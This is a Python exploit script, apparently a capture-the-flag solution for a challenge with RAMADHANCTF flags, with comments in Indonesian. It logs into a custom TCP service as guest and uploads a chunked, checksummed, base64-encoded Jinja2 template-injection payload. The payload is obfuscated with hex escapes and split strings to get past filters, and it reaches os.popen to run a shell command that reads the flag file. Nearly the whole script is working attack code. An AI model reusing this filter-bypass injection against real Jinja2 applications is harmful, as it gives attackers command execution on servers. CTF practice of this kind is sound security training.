#!/usr/bin/env python3
import base64
import hashlib
import re
import socket
import sys
import zlib

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 835

PAYLOAD = (
    r"{{lipsum|attr('\x5f\x5fglobals\x5f\x5f')"
    r"|attr('get')('\x5f\x5fbuiltins\x5f\x5f')"
    r"|attr('get')('\x5f\x5fim'~'port\x5f\x5f')"
    r"('o'~'s')"
    r"|attr('po'~'pen')('c'~'at fl'~'ag*')"
    r"|attr('re'~'ad')()"
    r"}}"
)


def build_commands(payload: str) -> list[str]:
    b64 = base64.b64encode(payload.encode()).decode()
    chunks = [b64[i:i + 32] for i in range(0, len(b64), 32)]
    joined = "".join(chunks)

    cmds = ["AUTH guest:guest", "MODE J2"]
    for i, chunk in enumerate(chunks, 1):
        crc = f"{zlib.crc32(chunk.encode()) & 0xFFFFFFFF:08x}"
        cmds.append(f"PUSH {i:04d}:{chunk}:{crc}")
    cmds.append(f"LOCK {hashlib.sha256(joined.encode()).hexdigest()}")
    cmds.append("RENDER")
    return cmds


def talk(host: str, port: int, commands: list[str]) -> str:
    result = ""
    with socket.create_connection((host, port), timeout=10) as s:
        s.settimeout(10)

        # baca prompt awal
        buf = b""
        while not buf.endswith(b">> "):
            buf += s.recv(1)

        for cmd in commands:
            s.sendall((cmd + "\n").encode())

            # baca respons hingga prompt berikutnya atau EOF
            buf = b""
            while True:
                chunk = s.recv(4096)
                if not chunk:
                    break
                buf += chunk
                if buf.endswith(b">> "):
                    buf = buf[:-3]
                    break

            resp = buf.decode(errors="ignore").strip()
            print(f"  [{cmd[:48]}] -> {resp}")
            result += resp + "\n"

    return result


def main() -> int:
    print(f"[*] Target  : {HOST}:{PORT}")
    print(f"[*] Payload : {PAYLOAD}\n")

    commands = build_commands(PAYLOAD)
    output = talk(HOST, PORT, commands)

    match = re.search(r"RAMADHANCTF\{[^}]+\}", output)
    if match:
        print(f"\n[+] FLAG -> {match.group(0)}")
        return 0

    print("\n[-] Flag tidak ditemukan.")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())